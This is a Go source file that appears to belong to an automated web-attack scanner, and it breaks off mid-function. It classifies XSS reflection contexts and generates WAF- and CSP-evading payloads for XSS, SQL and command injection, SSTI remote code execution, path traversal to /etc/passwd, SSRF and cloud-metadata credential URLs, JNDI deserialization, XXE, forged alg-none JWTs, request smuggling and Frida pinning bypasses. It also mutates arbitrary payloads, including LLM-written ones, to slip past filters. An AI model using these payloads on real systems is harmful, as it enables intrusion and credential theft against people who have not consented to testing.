package payload

import (
	"encoding/base64"
	"fmt"
	"sort"
	"strings"
	"unicode/utf16"
)

// AdaptiveSpec describes the observed target context and failure/WAF signature used to
// dynamically synthesize non-static evasion & context-breakout payloads.
type AdaptiveSpec struct {
	VulnClass      string   `json:"vuln_class"` // xss|sqli|rce|ssti|traversal|ssrf|xxe|deserialization|auth_bypass|prototype_pollution|crlf
	Context        string   `json:"context"`    // html_text|html_attr|html_attr_dq|html_attr_sq|html_attr_unquoted|js_string|js_string_dq|js_template|uri_attr|sql_int|sql_str|cmd_posix|cmd_win|path|template
	WAFVendor      string   `json:"waf_vendor"` // cloudflare|modsecurity|aws_waf|imperva|akamai|safeline|btwaf|""
	StackHint      string   `json:"stack_hint"` // php|python|node|java|go|dotnet|mysql|postgres|mssql|sqlite|mongo|oracle
	CSPHeader      string   `json:"csp_header"`
	BaseValue      string   `json:"base_value"`
	Nonce          string   `json:"nonce"`
	TargetHost     string   `json:"target_host"`
	CallbackURL    string   `json:"callback_url"`
	SurvivingChars string   `json:"surviving_chars"`
	BlockedTokens  []string `json:"blocked_tokens,omitempty"`
}

// DetectXSSContext classifies where an HTTP reflection canary landed (html_text, html_attr_dq,
// html_attr_sq, html_attr_unquoted, js_string, js_string_dq, js_template, uri_attr) and which
// metacharacters survived server-side sanitization.
func DetectXSSContext(body, marker string) (ctxType string, surviving string) {
	if marker == "" {
		return "html_text", ""
	}
	idx := strings.Index(body, marker)
	if idx < 0 {
		return "none", ""
	}
	winEnd := idx + len(marker) + 12
	if winEnd > len(body) {
		winEnd = len(body)
	}
	after := body[idx+len(marker) : winEnd]
	for _, ch := range []string{`"`, `'`, `<`, `>`, "`", `/`, `(`, `)`} {
		if strings.Contains(after, ch) {
			surviving += ch
		}
	}

	prefix := body[:idx]
	lowPrefix := strings.ToLower(prefix)
	lastScriptOpen := strings.LastIndex(lowPrefix, "<script")
	lastScriptClose := strings.LastIndex(lowPrefix, "</script")
	if lastScriptOpen >= 0 && lastScriptOpen > lastScriptClose {
		sq := strings.Count(prefix[lastScriptOpen:], "'") - strings.Count(prefix[lastScriptOpen:], `\'`)
		dq := strings.Count(prefix[lastScriptOpen:], `"`) - strings.Count(prefix[lastScriptOpen:], `\"`)
		bt := strings.Count(prefix[lastScriptOpen:], "`") - strings.Count(prefix[lastScriptOpen:], "\\`")
		switch {
		case bt%2 == 1:
			return "js_template", surviving
		case dq%2 == 1:
			return "js_string_dq", surviving
		case sq%2 == 1:
			return "js_string", surviving
		default:
			return "script_block", surviving
		}
	}

	lastLT := strings.LastIndexByte(prefix, '<')
	lastGT := strings.LastIndexByte(prefix, '>')
	if lastLT >= 0 && lastLT > lastGT {
		tagPart := prefix[lastLT:]
		lowTag := strings.ToLower(tagPart)
		for _, uriAttr := range []string{"href=", "src=", "action=", "formaction=", "data=", "xlink:href="} {
			if pos := strings.LastIndex(lowTag, uriAttr); pos >= 0 && len(lowTag)-pos <= len(uriAttr)+4 {
				return "uri_attr", surviving
			}
		}
		lastDQ := strings.LastIndexByte(tagPart, '"')
		lastSQ := strings.LastIndexByte(tagPart, '\'')
		lastEQ := strings.LastIndexByte(tagPart, '=')
		switch {
		case lastDQ > lastEQ && (strings.Count(tagPart, `"`)%2 == 1):
			return "html_attr_dq", surviving
		case lastSQ > lastEQ && (strings.Count(tagPart, `'`)%2 == 1):
			return "html_attr_sq", surviving
		case lastEQ >= 0:
			return "html_attr_unquoted", surviving
		default:
			return "html_attr", surviving
		}
	}
	return "html_text", surviving
}

// AdaptiveCandidate represents a synthesized probe payload paired with its mutation rationale.
type AdaptiveCandidate struct {
	Payload        string `json:"payload"`
	Technique      string `json:"technique"`
	Context        string `json:"context,omitempty"`
	ConstraintsMet bool   `json:"constraints_met,omitempty"`
}

// SynthesizeAdaptivePayloads dynamically generates context-aware, WAF-adapted, and stack-tuned
// payloads instead of relying on fixed static probe lists.
func SynthesizeAdaptivePayloads(spec AdaptiveSpec) []AdaptiveCandidate {
	cls := strings.ToLower(strings.TrimSpace(spec.VulnClass))
	ctx := strings.ToLower(strings.TrimSpace(spec.Context))
	waf := strings.ToLower(strings.TrimSpace(spec.WAFVendor))
	stack := strings.ToLower(strings.TrimSpace(spec.StackHint))
	nonce := strings.TrimSpace(spec.Nonce)
	if nonce == "" {
		nonce = "ax9k2"
	}
	base := spec.BaseValue
	if base == "" {
		base = "1"
	}

	var out []AdaptiveCandidate
	seen := map[string]bool{}
	add := func(p, tech, pctx string) {
		if p == "" || seen[p] {
			return
		}
		seen[p] = true
		out = append(out, AdaptiveCandidate{Payload: p, Technique: tech, Context: pctx})
	}

	switch cls {
	case "xss":
		cspDirs := parseCSPDirectives(spec.CSPHeader)
		cspLow := strings.ToLower(spec.CSPHeader)
		scriptSrc := cspDirs["script-src"]
		if scriptSrc == "" {
			scriptSrc = cspDirs["script-src-elem"]
		}
		if scriptSrc == "" {
			scriptSrc = cspDirs["default-src"]
		}
		// Dynamically break out of the observed reflection context first
		switch ctx {
		case "js_string":
			add(fmt.Sprintf(`';alert('%s');//`, nonce), "js_single_quote_breakout", "js_string")
			add(fmt.Sprintf(`'-alert('%s')-'`, nonce), "js_single_quote_arith_breakout", "js_string")
			add(fmt.Sprintf(`</script><script>alert('%s')</script>`, nonce), "script_tag_close_breakout", "js_string")
			add(fmt.Sprintf(`\u0027-alert('%s')-\u0027`, nonce), "unicode_escaped_js_expr", "js_string")
		case "js_string_dq":
			add(fmt.Sprintf(`";alert("%s");//`, nonce), "js_double_quote_breakout", "js_string_dq")
			add(fmt.Sprintf(`"-alert("%s")-"`, nonce), "js_double_quote_arith_breakout", "js_string_dq")
			add(fmt.Sprintf(`</script><img src=x onerror=alert('%s')>`, nonce), "script_close_img_onerror", "js_string_dq")
			add(fmt.Sprintf(`\u0022-alert('%s')-\u0022`, nonce), "unicode_escaped_dq_expr", "js_string_dq")
		case "js_template":
			add(fmt.Sprintf(`${alert('%s')}`, nonce), "template_literal_interp", "js_template")
			add("`+alert('"+nonce+"')+`", "template_literal_backtick_break", "js_template")
		case "script_block":
			add(fmt.Sprintf(`alert('%s');//`, nonce), "raw_script_block_exec", "script_block")
			add(fmt.Sprintf(`(0,eval)("al"+"ert('%s')")`, nonce), "eval_concat_script_block", "script_block")
		case "html_attr", "html_attr_dq", "html_attr_sq", "html_attr_unquoted":
			if ctx != "html_attr_sq" {
				add(fmt.Sprintf(`" onfocus=alert('%s') autofocus="`, nonce), "attr_double_quote_event", ctx)
				add(fmt.Sprintf(`"style="animation-name:x" onanimationstart=alert('%s') "`, nonce), "attr_css_animation_event", ctx)
			}
			if ctx != "html_attr_dq" {
				add(fmt.Sprintf(`' onmouseover=alert('%s') autofocus='`, nonce), "attr_single_quote_event", ctx)
			}
			if ctx == "html_attr_unquoted" {
				add(fmt.Sprintf(` x onfocus=alert('%s') autofocus`, nonce), "attr_unquoted_space_event", ctx)
			}
			add(fmt.Sprintf(`"><svg/onload=alert('%s')>`, nonce), "attr_tag_close_svg", ctx)
			add(fmt.Sprintf(`"><details open ontoggle=top['con'+'firm']('%s')>`, nonce), "attr_tag_close_details_ontoggle", ctx)
			add(fmt.Sprintf(`"><input autofocus onfocus=window['eval'](atob('ZG9jdW1lbnQudGl0bGU9IlhTUyI=')) data-n="%s">`, nonce), "attr_tag_close_input_onfocus", ctx)
			add(fmt.Sprintf(`"><svg><animate onbegin=top['ev'+'al']('document.title="%s"') attributeName=x dur=1s>`, nonce), "attr_tag_close_svg_animate_onbegin", ctx)
		case "css_style":
			add(fmt.Sprintf(`");}</style><details open ontoggle=confirm('%s')>`, nonce), "css_style_tag_escape_ontoggle", ctx)
			add(fmt.Sprintf(`"><details open ontoggle=document.title='%s'>`, nonce), "style_attr_close_details_ontoggle", ctx)
			add(fmt.Sprintf(`" oncontentvisibilityautostatechange="document.title='%s'" style="content-visibility:auto;`, nonce), "style_attr_content_visibility_event", ctx)
		case "uri_attr":
			add(fmt.Sprintf(`javascript:alert('%s')//`, nonce), "javascript_uri", "uri_attr")
			add(fmt.Sprintf(`java%%09script:alert('%s')`, nonce), "tab_obfuscated_js_uri", "uri_attr")
			add(fmt.Sprintf(`&#x6a;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;:alert('%s')`, nonce), "html_entity_js_uri", "uri_attr")
			add(fmt.Sprintf(`data:text/html,<script>alert('%s')</script>`, nonce), "data_uri_html_script", "uri_attr")
		default:
			add(fmt.Sprintf(`<svg/onload=alert('%s')>`, nonce), "svg_onload", "html_text")
			add(fmt.Sprintf(`<details/open/ontoggle=alert('%s')>`, nonce), "details_ontoggle", "html_text")
			add(fmt.Sprintf(`<img src=x onerror=alert('%s')>`, nonce), "img_onerror", "html_text")
			add(fmt.Sprintf(`<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert('%s')>`, nonce), "mutation_xss_namespace", "html_text")
		}
		if waf != "" || cspLow != "" {
			// WAF/CSP differential mutations: DOM clobbering, base-uri, eventless tags, non-onload/onerror triggers
			add(fmt.Sprintf(`"><details open ontoggle=top['al'+'ert']('%s')>`, nonce), "waf_details_ontoggle", ctx)
			add(fmt.Sprintf(`"><input autofocus onfocus=top['con'+'firm']('%s')>`, nonce), "waf_input_autofocus_onfocus", ctx)
			add(fmt.Sprintf(`"><svg><animate onbegin=top['con'+'firm']('%s') attributeName=x dur=1s>`, nonce), "waf_svg_animate_onbegin", ctx)
			add(fmt.Sprintf(`"><div style="content-visibility:auto" oncontentvisibilityautostatechange=document.title='%s'>`, nonce), "waf_content_visibility_event", ctx)
			add(fmt.Sprintf(`<svg/onload=top['al'+'ert']('%s')>`, nonce), "waf_bracket_string_concat", ctx)
			add(fmt.Sprintf(`<img/src=1/onerror=(confirm)('%s')>`, nonce), "waf_slash_attr_confirm", ctx)
			add(fmt.Sprintf(`<a id=defaultAvatar href="javascript:alert('%s')">x</a>`, nonce), "dom_clobber_anchor", ctx)
			add(fmt.Sprintf(`<iframe srcdoc="<script>parent.postMessage('%s','*')</script>">`, nonce), "iframe_srcdoc_postmessage", ctx)
			if _, hasBase := cspDirs["base-uri"]; !hasBase && (strings.Contains(scriptSrc, "strict-dynamic") || strings.Contains(scriptSrc, "nonce-")) {
				add(`<base href="https://example.invalid/`+nonce+`/">`, "csp_missing_base_uri_dangling", ctx)
			}
			if strings.Contains(scriptSrc, "unsafe-eval") || strings.Contains(scriptSrc, "ajax.googleapis") || strings.Contains(scriptSrc, "cdnjs") || strings.Contains(scriptSrc, "jsdelivr") || strings.Contains(scriptSrc, "unpkg") {
				add(`<script src="https://ajax.googleapis.com/ajax/libs/angularjs/1.8.2/angular.min.js"></script><div ng-app ng-csp>{{$eval.constructor("alert('`+nonce+`')")()}}</div>`, "csp_angularjs_cdn_gadget", ctx)
			}
			if objSrc, hasObj := cspDirs["object-src"]; !hasObj || (!strings.Contains(objSrc, "'none'") && scriptSrc != "") {
				add(`<object data="data:text/html,<script>alert('`+nonce+`')</script>"></object>`, "csp_missing_object_src_none", ctx)
			}
			if strings.Contains(scriptSrc, "data:") {
				add(`<script src="data:text/javascript,alert('`+nonce+`')"></script>`, "csp_data_scheme_script", ctx)
			}
		}

	case "sqli":
		quote := "'"
		if ctx == "sql_int" {
			quote = ""
		}
		if waf == "cloudflare" || waf == "modsecurity" || waf == "safeline" || waf == "aws_waf" || waf == "generic" || waf != "" {
			add(base+quote+`/*!50000OR*/1=1#`, "mysql_versioned_comment_waf_bypass", ctx)
			add(base+quote+`%0aOR%0a1=1--%20`, "newline_whitespace_waf_bypass", ctx)
			add(base+quote+` OR/**/'`+nonce+`'='`+nonce+`-- `, "inline_comment_boolean", ctx)
			add(base+quote+`||1=1-- `, "logical_pipe_or", ctx)
		} else {
			add(base+quote+` AND 1=1-- `, "boolean_true_probe", ctx)
			add(base+quote+` AND 1=2-- `, "boolean_false_probe", ctx)
		}
		switch {
		case strings.Contains(stack, "postgres"):
			add(base+quote+`;SELECT pg_sleep(5)-- `, "postgres_stacked_sleep", ctx)
			add(base+quote+` AND 1=CAST(CHR(97)||CHR(120) AS INT)-- `, "postgres_cast_error", ctx)
		case strings.Contains(stack, "mssql"):
			add(base+quote+`;WAITFOR DELAY '0:0:5'-- `, "mssql_waitfor_sleep", ctx)
		case strings.Contains(stack, "sqlite"):
			add(base+quote+` AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))-- `, "sqlite_heavy_blob_delay", ctx)
		case strings.Contains(stack, "mongo"):
			add(`{"$ne":null}`, "mongo_ne_type_confusion", "json")
			add(`{"$regex":"^.*"}`, "mongo_regex_extract", "json")
		default:
			add(base+quote+` AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT('`+nonce+`',FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- `, "mysql_floor_rand_error", ctx)
		}

	case "rce":
		if strings.Contains(ctx, "win") || strings.Contains(stack, "win") || strings.Contains(stack, "dotnet") {
			add(`&echo `+nonce, "cmd_amp_echo", "cmd_win")
			add(`|set /a 1337+7331`, "cmd_arith_probe", "cmd_win")
			psCmd := "Write-Output '" + nonce + "'"
			u16 := utf16.Encode([]rune(psCmd))
			rawBytes := make([]byte, 0, len(u16)*2)
			for _, w := range u16 {
				rawBytes = append(rawBytes, byte(w), byte(w>>8))
			}
			add(`;powershell -Enc `+base64.StdEncoding.EncodeToString(rawBytes), "powershell_enc", "cmd_win")
		} else {
			add(`;printf '`+nonce+`'`, "posix_printf", "cmd_posix")
			add(`$(printf '`+nonce+`')`, "posix_cmdsubst", "cmd_posix")
			if waf != "" {
				// $IFS$9 / quote splitting / wildcard binary evasion
				add(`;p'r'intf$IFS'`+nonce+`'`, "waf_ifs_quote_split_rce", "cmd_posix")
				add("\n/bin/sh -c 'echo "+nonce+"'", "newline_subshell_rce", "cmd_posix")
				add(`;/???/bin/echo`+"${IFS}"+nonce, "glob_path_rce", "cmd_posix")
			}
		}

	case "ssti":
		// Compute dynamic non-collision integer arithmetic from nonce bytes
		a, b := deriveArithmeticFactors(nonce)
		expr := fmt.Sprintf("%d*%d", a, b)
		add("{{"+expr+"}}", "jinja_twig_ssti", "template")
		add("${"+expr+"}", "el_freemarker_ssti", "template")
		add("<%= "+expr+" %>", "erb_ejs_ssti", "template")
		add("#{"+expr+"}", "ruby_pebble_ssti", "template")
		add("*{"+expr+"}", "thymeleaf_ssti", "template")
		if strings.Contains(stack, "python") || strings.Contains(stack, "jinja") {
			add(`{{cycler.__init__.__globals__.os.popen('echo `+nonce+`').read()}}`, "jinja2_cycler_rce", "template")
		}

	case "traversal":
		add("../../../../../../../etc/passwd", "dotdot_unix_passwd", "path")
		add("..%2f..%2f..%2f..%2fetc%2fpasswd", "single_urlencoded_traversal", "path")
		add("..%252f..%252f..%252f..%252fetc%252fpasswd", "double_urlencoded_traversal", "path")
		add("..;/..;/..;/..;/etc/passwd", "spring_tomcat_semicolon_traversal", "path")
		add("....//....//....//....//etc/passwd", "non_recursive_strip_bypass", "path")
		add("..%c0%af..%c0%af..%c0%afetc/passwd", "overlong_utf8_slash", "path")
		add(`..\..\..\..\windows\win.ini`, "windows_backslash_ini", "path")
		if strings.Contains(stack, "php") {
			add("php://filter/convert.base64-encode/resource=/etc/passwd", "php_filter_b64", "path")
		}
	case "ssrf":
		cb := strings.TrimRight(spec.CallbackURL, "/")
		if cb == "" {
			cb = "http://169.254.169.254"
		}
		trusted := spec.TargetHost
		if trusted == "" {
			trusted = "trusted.local"
		}
		cbHost := strings.TrimPrefix(strings.TrimPrefix(cb, "https://"), "http://")
		add(cb+"/"+nonce, "direct_callback_or_imds", "url")
		add("http://"+trusted+"@"+cbHost+"/"+nonce, "userinfo_at_parser_diff", "url")
		add(cb+"#@"+trusted+"/"+nonce, "fragment_at_parser_diff", "url")
		add(cb+`\.\`+trusted+"/"+nonce, "backslash_authority_diff", "url")
		add("http://0xa9fea9fe/latest/meta-data/", "hex_ip_imds", "url")
		add("http://0251.0376.0251.0376/latest/meta-data/", "octal_ip_imds", "url")
		add("http://[::ffff:169.254.169.254]/latest/meta-data/", "ipv6_mapped_imds", "url")
		add("http://127.1:80/"+nonce, "short_loopback_ip", "url")
	case "deserialization":
		oob := spec.CallbackURL
		if oob == "" {
			oob = "http://127.0.0.1:9/" + nonce
		}
		add(`{"@type":"java.net.Inet4Address","val":"`+nonce+`.invalid"}`, "fastjson_autotype_probe", "json")
		add(`{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"`+oob+`","autoCommit":true}`, "fastjson_jndi_oob", "json")
		add(`["org.springframework.context.support.ClassPathXmlApplicationContext","`+oob+`/spring.xml"]`, "jackson_enable_default_typing", "json")
		add(`!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["`+oob+`"]]]]`, "snakeyaml_urlclassloader", "yaml")
		add(`O:8:"stdClass":1:{s:5:"artex";s:8:"`+nonce+`";}`, "php_unserialize_probe", "raw")
	case "xxe":
		oob := spec.CallbackURL
		if oob == "" && spec.TargetHost != "" {
			oob = "http://" + spec.TargetHost + "/" + nonce
		}
		if oob == "" {
			oob = "http://127.0.0.1:9/" + nonce
		}
		add(`<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE artex [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><v>&xxe;</v></root>`, "xxe_file_passwd", "xml")
		add(`<?xml version="1.0"?><!DOCTYPE a [<!ENTITY % e SYSTEM "`+oob+`">%e;]><a/>`, "xxe_oob_param_entity", "xml")
		add(`<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></root>`, "xxe_xinclude_passwd", "xml")
	case "prototype_pollution":
		add("__proto__[artexPp"+nonce+"]=polluted_"+nonce, "query_proto_bracket", "query")
		add("constructor[prototype][artexPp"+nonce+"]=polluted_"+nonce, "query_constructor_proto", "query")
		add("%5f%5fproto%5f%5f%5BartexPp"+nonce+"%5D=polluted_"+nonce, "encoded_proto_bracket", "query")
		add(`{"__proto__":{"artexPp`+nonce+`":"polluted_`+nonce+`"}}`, "json_proto_merge", "json")
	case "crlf":
		add("1%0d%0aX-Artex-CRLF: "+nonce, "crlf_encoded", "header")
		add("1%0aX-Artex-CRLF: "+nonce, "lf_encoded", "header")
		add("1%E5%98%8A%E5%98%8DX-Artex-CRLF: "+nonce, "utf8_overlong_crlf", "header")
	case "auth_bypass", "auth":
		add("admin", "param_role_tamper", ctx)
		add(`{"role":"admin","is_admin":true}`, "json_role_escalation", "json")
		add("/admin;."+nonce, "semicolon_path_bypass", "path")
		add("X-Original-URL: /admin", "header_original_url_bypass", "header")
		add("X-Forwarded-For: 127.0.0.1", "header_xff_bypass", "header")
	case "redirect", "open_redirect":
		host := strings.TrimSpace(spec.TargetHost)
		if host == "" {
			host = "trusted.local"
		}
		cbHost := "callback.invalid"
		if cb := strings.TrimSpace(spec.CallbackURL); cb != "" {
			cbHost = strings.TrimPrefix(strings.TrimPrefix(strings.TrimSuffix(cb, "/"), "https://"), "http://")
			if i := strings.IndexByte(cbHost, '/'); i >= 0 {
				cbHost = cbHost[:i]
			}
		}
		add("https://"+cbHost+"/"+nonce, "external_https_redirect", "url")
		add("//"+cbHost+"/"+nonce, "protocol_relative_redirect", "url")
		add("https://"+host+"@"+cbHost+"/"+nonce, "userinfo_at_redirect", "url")
		add("https://"+cbHost+"\\@"+host+"/"+nonce, "backslash_authority_redirect", "url")
		add(`/\`+cbHost+`/`+nonce, "slash_backslash_redirect", "url")
	case "cors":
		host := strings.TrimSpace(spec.TargetHost)
		if host == "" {
			host = "example.com"
		}
		cbOrigin := "https://callback.invalid"
		if cb := strings.TrimSpace(spec.CallbackURL); cb != "" {
			cbOrigin = strings.TrimRight(cb, "/")
		}
		add(cbOrigin, "arbitrary_origin", "header")
		add("null", "null_origin", "header")
		add("https://"+host+".invalid", "prefix_suffix_origin", "header")
		add("https://sub"+host, "unanchored_suffix_origin", "header")
	case "graphql":
		add(`{"query":"{__schema{queryType{name} types{name fields{name}}}}"}`, "graphql_introspection", "graphql")
		add(`{"query":"query{a1:__typename a2:__typename a3:__typename}"}`, "graphql_alias_batch_probe", "graphql")
		add(`{"query":"{__type(name:\"User\"){name fields{name}}}"}`, "graphql_type_suggestion_probe", "graphql")
	case "jwt":
		noneHdr := base64.RawURLEncoding.EncodeToString([]byte(`{"alg":"none","typ":"JWT"}`))
		noneBody := base64.RawURLEncoding.EncodeToString([]byte(fmt.Sprintf(`{"sub":"admin","role":"admin","nonce":%q}`, nonce)))
		add(noneHdr+"."+noneBody+".", "jwt_alg_none_admin", "jwt")
		add(`{"alg":"HS256","kid":"../../../../dev/null","typ":"JWT"}`, "jwt_kid_dev_null_header", "jwt")
		add(`{"alg":"HS256","kid":"' UNION SELECT '`+nonce+`'--","typ":"JWT"}`, "jwt_kid_sqli_header", "jwt")
	case "grpc", "websocket":
		add(`{"Origin":"https://evil.example","upgrade":"websocket"}`, "cswsh_arbitrary_origin", "ws")
		add(`{"grpc-metadata-x-user-id":"admin","grpc-metadata-x-role":"admin"}`, "grpc_gateway_identity_header", "grpc")
	case "smuggling":
		add("POST / HTTP/1.1\r\nHost: "+spec.TargetHost+"\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n1\r\nZ\r\nQ", "cl_te_desync_probe", "raw_http")
		add("GET / HTTP/1.1\r\nHost: "+spec.TargetHost+"\r\nConnection: Upgrade, HTTP2-Settings\r\nUpgrade: h2c\r\nHTTP2-Settings: AAMAAABkAARAAAAAAAIAAAAA\r\n\r\n", "h2c_upgrade_smuggle_probe", "raw_http")
	case "cloud_metadata", "cloud":
		add("http://169.254.169.254/latest/meta-data/iam/security-credentials/", "aws_imdsv1_role_list", "cloud")
		add("http://[::ffff:169.254.169.254]/latest/meta-data/iam/security-credentials/", "aws_imds_ipv6_mapped", "cloud")
		add("http://0xa9fea9fe/latest/meta-data/iam/security-credentials/", "aws_imds_hex_ip", "cloud")
		add("http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/", "gcp_metadata_sa_list", "cloud")
		add("http://169.254.169.254/metadata/instance?api-version=2021-02-01", "azure_imds_instance", "cloud")
	case "k8s_rbac", "k8s":
		add(`{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectAccessReview","spec":{"resourceAttributes":{"verb":"*","resource":"*"}}}`, "k8s_self_subject_access_review", "k8s")
		add("GET /_ping HTTP/1.1\r\nHost: localhost\r\n\r\n", "docker_sock_readonly_ping", "container")
	case "cicd":
		add(`${{ github.event.issue.title }}`, "gha_untrusted_issue_title_expr", "yaml")
		add("pull_request_target + actions/checkout ref=github.event.pull_request.head.sha", "gha_pwn_request_pattern", "yaml")
	case "firebase_baas", "firebase":
		add("/.json?shallow=true", "firebase_rtdb_shallow_readonly", "baas")
		add("/rest/v1/?apikey=", "supabase_openapi_rls_probe", "baas")
	case "android_intent":
		add(`adb shell am start -n "<pkg>/<exported_activity>" --es url "https://example.invalid/`+nonce+`"`, "android_intent_url_extra", "adb")
		add(`intent://open#Intent;scheme=app;S.url=https://example.invalid/`+nonce+`;end`, "android_intent_uri_scheme", "uri")
	case "android_provider":
		add(`adb shell content query --uri "content://<authority>/%2e%2e%2fshared_prefs"`, "android_provider_traversal", "adb")
		add(`adb shell content query --uri "content://<authority>/items" --projection "* FROM sqlite_master--"`, "android_provider_sqli_projection", "adb")
	case "android_webview":
		add(`file:///data/data/<pkg>/shared_prefs/`, "android_webview_file_access_probe", "webview")
		add(`https://<allow_host>.evil.example/`+nonce, "android_webview_origin_suffix_bypass", "webview")
	case "android_frida":
		add(`Java.perform(function(){var T=Java.use('com.android.org.conscrypt.TrustManagerImpl');T.verifyChain.implementation=function(a){return a;};});`, "frida_trustmanager_pinning_bypass", "frida")
		add(`Java.perform(function(){var C=Java.use('okhttp3.CertificatePinner');C.check.overload('java.lang.String','java.util.List').implementation=function(){};});`, "frida_okhttp3_pinning_bypass", "frida")
	}
	// Inject constraint-resilient alternate syntax vectors for core web/template/SQL classes
	// without colliding with primary switch cases above.
	switch cls {
	case "xss":
		add(`"><details/open/ontoggle=confirm(1)>`, "html_details_slash_ontoggle", "html")
		add(`"><svg><animate onbegin=confirm(1) attributeName=x dur=1s>`, "svg_animate_onbegin", "html")
		add(`<button popovertarget=x>x</button><div popover id=x onbeforetoggle=confirm(1)>`, "html5_popover_beforetoggle", "html")
		add(`"><img src=x onerror=alert`+"`"+nonce+"`"+`>`, "noparen_backtick_template_call", "html")
		add(`throw/**/onerror=alert,'`+nonce+`'`, "js_throw_onerror_noparen", "js")
		add(`Reflect.apply(confirm,null,[1])`, "js_reflect_apply_obfuscated", "js")
		add(`<form id=x><input name=y></form>`, "dom_clobber_gadget_probe", "csp")
	case "sqli":
		add(`1/**/OR/**/1=1`, "sqli_comment_spaceless", "sql")
		add(`1%0aOR%0a1=1`, "sqli_newline_spaceless", "sql")
		add(`0/**/UNION/**/ALL/**/SELECT/**/1,2,3`, "sqli_union_comment_spaceless", "sql")
		add(`1 AND (SELECT CASE WHEN (1=1) THEN 1 ELSE 1/0 END)=1`, "sqli_error_case_oracle", "sql")
	case "ssti":
		add(`{{lipsum|attr('\x5f\x5fglobals\x5f\x5f')}}`, "jinja_attr_hex_underscore_bypass", "template")
		add(`{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')}}`, "jinja_attr_nodot_nobrack", "template")
		add(`__${T(java.lang.Runtime)}__::.x`, "spring_spel_path_eval", "template")
	}
	return filterAdaptiveByConstraints(out, spec)
}

func filterAdaptiveByConstraints(in []AdaptiveCandidate, spec AdaptiveSpec) []AdaptiveCandidate {
	if len(in) == 0 {
		return in
	}
	var blocked []string
	for _, b := range spec.BlockedTokens {
		lb := strings.ToLower(strings.TrimSpace(b))
		if lb == "" || lb == "baseline" || lb == "post_form" || lb == "post_json" || lb == "json_unicode" {
			continue
		}
		blocked = append(blocked, lb)
	}
	// When SurvivingChars was measured from reflection output (subset of metacharacters),
	// track which metacharacters were stripped so incompatible payloads are flagged & demoted.
	survSet := strings.TrimSpace(spec.SurvivingChars)
	checkSurv := survSet != ""
	trackedMetachars := []byte{'"', '\'', '<', '>', '`', '(', ')'}
	strippedMetachars := make([]byte, 0, len(trackedMetachars))
	if checkSurv {
		for _, ch := range trackedMetachars {
			if strings.IndexByte(survSet, ch) < 0 {
				strippedMetachars = append(strippedMetachars, ch)
			}
		}
	}

	for i := range in {
		lowP := strings.ToLower(in[i].Payload)
		clean := true
		for _, bt := range blocked {
			if strings.Contains(lowP, bt) {
				clean = false
				break
			}
		}
		if clean && checkSurv && len(strippedMetachars) > 0 && in[i].Context != "json" && in[i].Context != "header" && in[i].Context != "adb" && in[i].Context != "frida" {
			for _, missing := range strippedMetachars {
				if strings.IndexByte(in[i].Payload, missing) >= 0 {
					// Escaped forms (\u003c / &#x3c;) do not contain raw metacharacters and still satisfy survival.
					clean = false
					break
				}
			}
		}
		in[i].ConstraintsMet = clean
	}
	sort.SliceStable(in, func(i, j int) bool {
		if in[i].ConstraintsMet != in[j].ConstraintsMet {
			return in[i].ConstraintsMet
		}
		return false
	})
	return in
}

// MutateForConstraints procedurally generates constraint-adapted variations (delimiter swaps,
// whitespace swaps, nested strip-filter bypasses, Unicode/entity/backslash encodings) from any
// caller-supplied raw payload list (including arbitrary LLM-authored custom payloads) without
// needing external static files.
func MutateForConstraints(rawPayloads []string, spec AdaptiveSpec) []AdaptiveCandidate {
	var out []AdaptiveCandidate
	seen := map[string]bool{}
	add := func(p, tech string) {
		p = strings.TrimSpace(p)
		if p == "" || seen[p] {
			return
		}
		seen[p] = true
		out = append(out, AdaptiveCandidate{
			Payload:   p,
			Technique: tech,
			Context:   spec.Context,
		})
	}
	tracks := SelectAdaptiveTransformTracks(spec.BlockedTokens, spec.SurvivingChars, spec.VulnClass)
	for _, raw := range rawPayloads {
		raw = strings.TrimSpace(raw)
		if raw == "" {
			continue
		}
		add(raw, "custom_raw")
		// Procedural whitespace & nested-strip mutations
		if strings.Contains(raw, " ") {
			add(strings.ReplaceAll(raw, " ", "/**/"), "procedural_comment_ws")
			add(strings.ReplaceAll(raw, " ", "%09"), "procedural_tab_ws")
			add(strings.ReplaceAll(raw, " ", "/"), "procedural_slash_ws")
		}
		for _, bt := range spec.BlockedTokens {
			bt = strings.TrimSpace(bt)
			if len(bt) >= 3 && strings.Contains(strings.ToLower(raw), strings.ToLower(bt)) {
				mid := len(bt) / 2
				nested := bt[:mid] + bt + bt[mid:]
				add(strings.ReplaceAll(raw, bt, nested), "procedural_nested_strip_evasion")
			}
		}
		for ti, seq := range tracks {
			if ti >= 4 {
				break
			}
			enc := TransformWebPayload(raw, seq...)
			if enc != "" && enc != raw {
				add(enc, "procedural_enc_"+strings.Join(seq, "+"))
			}
		}
	}
	return filterAdaptiveByConstraints(out, spec)
}

// ExtractInlinePayloadsFromPATT optionally extracts executable code-block and Intruder
// lines from in-memory PayloadsAllTheThings search hits as AdaptiveCandidates.
// Returns nil safely when hits is empty (zero hard dependency on PATT).
func ExtractInlinePayloadsFromPATT(hits []PATTHit, maxPerHit int) []AdaptiveCandidate {
	if len(hits) == 0 {
		return nil
	}
	if maxPerHit <= 0 {
		maxPerHit = 3
	}
	var out []AdaptiveCandidate
	seen := map[string]bool{}
	for _, h := range hits {
		added := 0
		lines := strings.Split(strings.ReplaceAll(h.Snippet, "\r\n", "\n"), "\n")
		inFence := false
		for _, line := range lines {
			tr := strings.TrimSpace(line)
			if strings.HasPrefix(tr, "```") || strings.HasPrefix(tr, "~~~") {
				inFence = !inFence
				continue
			}
			if tr == "" || tr == "..." || strings.HasPrefix(tr, "#") || strings.HasPrefix(tr, "- ") || strings.HasPrefix(tr, "* ") {
				continue
			}
